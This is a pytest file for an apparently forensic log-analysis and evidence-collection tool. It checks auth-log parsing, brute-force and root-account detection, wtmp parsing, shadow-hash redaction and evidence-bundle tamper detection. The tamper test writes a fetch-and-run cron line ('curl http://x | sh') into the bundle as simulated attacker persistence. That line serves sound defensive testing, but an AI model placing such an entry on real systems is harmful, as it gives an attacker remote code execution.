import io
import json
import struct
import tarfile
from datetime import UTC, datetime

from cinder import collect, logs


def ts(text: str) -> float:
    return datetime.fromisoformat(text).replace(tzinfo=UTC).timestamp()


def test_syslog_year_comes_from_file_mtime_and_rolls_back(tree):
    tree.file(
        "/var/log/auth.log",
        "Dec 31 23:59:00 h sshd[1]: Accepted publickey for user from 10.0.0.5 port 1 ssh2\n"
        "Jan  2 00:00:01 h sshd[2]: Accepted publickey for user from 10.0.0.5 port 1 ssh2\n",
        mtime=ts("2027-01-02T00:00:05"),
    )
    records = logs.parse_auth(tree.root)
    assert [r.ts for r in records] == [ts("2026-12-31T23:59:00"), ts("2027-01-02T00:00:01")]


def test_brute_force_then_success(tree):
    lines = [
        f"Nov 28 03:00:{i:02d} h sshd[{i}]: Failed password for root from 203.0.113.9 port 1 ssh2" for i in range(12)
    ]
    lines.append("Nov 28 03:01:00 h sshd[99]: Accepted password for root from 203.0.113.9 port 1 ssh2")
    lines.append("2026-11-28T03:02:00.000000+00:00 h useradd[5]: new user: name=x, UID=0, GID=0, home=/root")
    tree.file("/var/log/auth.log", "\n".join(lines) + "\n", mtime=ts("2026-11-28T04:00:00"))
    rules = {(f.rule, f.severity) for f in logs.findings(logs.parse_auth(tree.root))}
    assert ("CIN-L001", "critical") in rules
    assert ("CIN-L003", "critical") in rules
    assert ("CIN-L005", "low") in rules


def test_wtmp_records(tree):
    def rec(kind, user, host, sec):
        return logs.UTMP.pack(
            kind, 0, 1, b"pts/0", b"ts/0", user.encode(), host.encode(), 0, 0, 0, sec, 0, 0, 0, 0, 0, b""
        )

    tree.file("/var/log/wtmp", rec(7, "root", "203.0.113.9", 1764298800) + rec(8, "", "", 1764299000))
    events = logs.parse_utmp(tree.root, "/var/log/wtmp")
    assert [(e.kind, e.subject) for e in events] == [("login", "root"), ("logout", "")]
    assert "from 203.0.113.9" in events[0].detail
    assert logs.UTMP.size == 384 == struct.calcsize("<hhi32s4s32s256shhiii4i20s")


def test_shadow_redaction_keeps_algorithm_and_lock_state():
    out = collect.redact_shadow(
        b"root:$y$j9T$salt$hash:19000:0:99999:7:::\nbin:*:19000::::::\nbob:!$6$s$h:1::::::\n"
    ).decode()
    assert "root:$y$<redacted>:19000" in out
    assert "bin:*:" in out
    assert "bob:!<redacted>:" in out
    assert "hash" not in out


def test_bundle_round_trip_and_tamper_detection(tree, tmp_path):
    tree.file("/etc/crontab", "* * * * * root true\n")
    tree.file("/etc/shadow", "root:$6$salt$secret:1::::::\n")
    bundle = tmp_path / "case" / "evidence.tar.gz"
    custody = collect.collect(tree.root, bundle, "CASE-1", "analyst")
    assert custody["case"] == "CASE-1" and custody["artifact_count"] >= 3
    assert collect.verify(bundle) == []
    assert bundle.stat().st_mode & 0o077 == 0

    with tarfile.open(bundle) as tar:
        manifest = json.loads(tar.extractfile("manifest.json").read())
        assert b"secret" not in tar.extractfile("artifacts/etc/shadow").read()
    shadow = next(e for e in manifest["artifacts"] if e["path"] == "/etc/shadow")
    assert shadow["transform"] == "password-hashes-redacted" and shadow["sha256"] != shadow["stored_sha256"]

    tampered = tmp_path / "tampered.tar.gz"
    with tarfile.open(bundle) as src, tarfile.open(tampered, "w:gz") as dst:
        for member in src.getmembers():
            data = src.extractfile(member).read()
            if member.name == "artifacts/etc/crontab":
                data = b"* * * * * root curl http://x | sh\n"
                member.size = len(data)
            dst.addfile(member, io.BytesIO(data))
    assert collect.verify(tampered) == ["altered: /etc/crontab"]


def test_bundle_is_never_overwritten(tree, tmp_path):
    bundle = tmp_path / "b.tar.gz"
    bundle.write_text("existing evidence")
    try:
        collect.collect(tree.root, bundle, "x")
    except FileExistsError:
        pass
    else:
        raise AssertionError("overwrote an existing bundle")
    assert bundle.read_text() == "existing evidence"
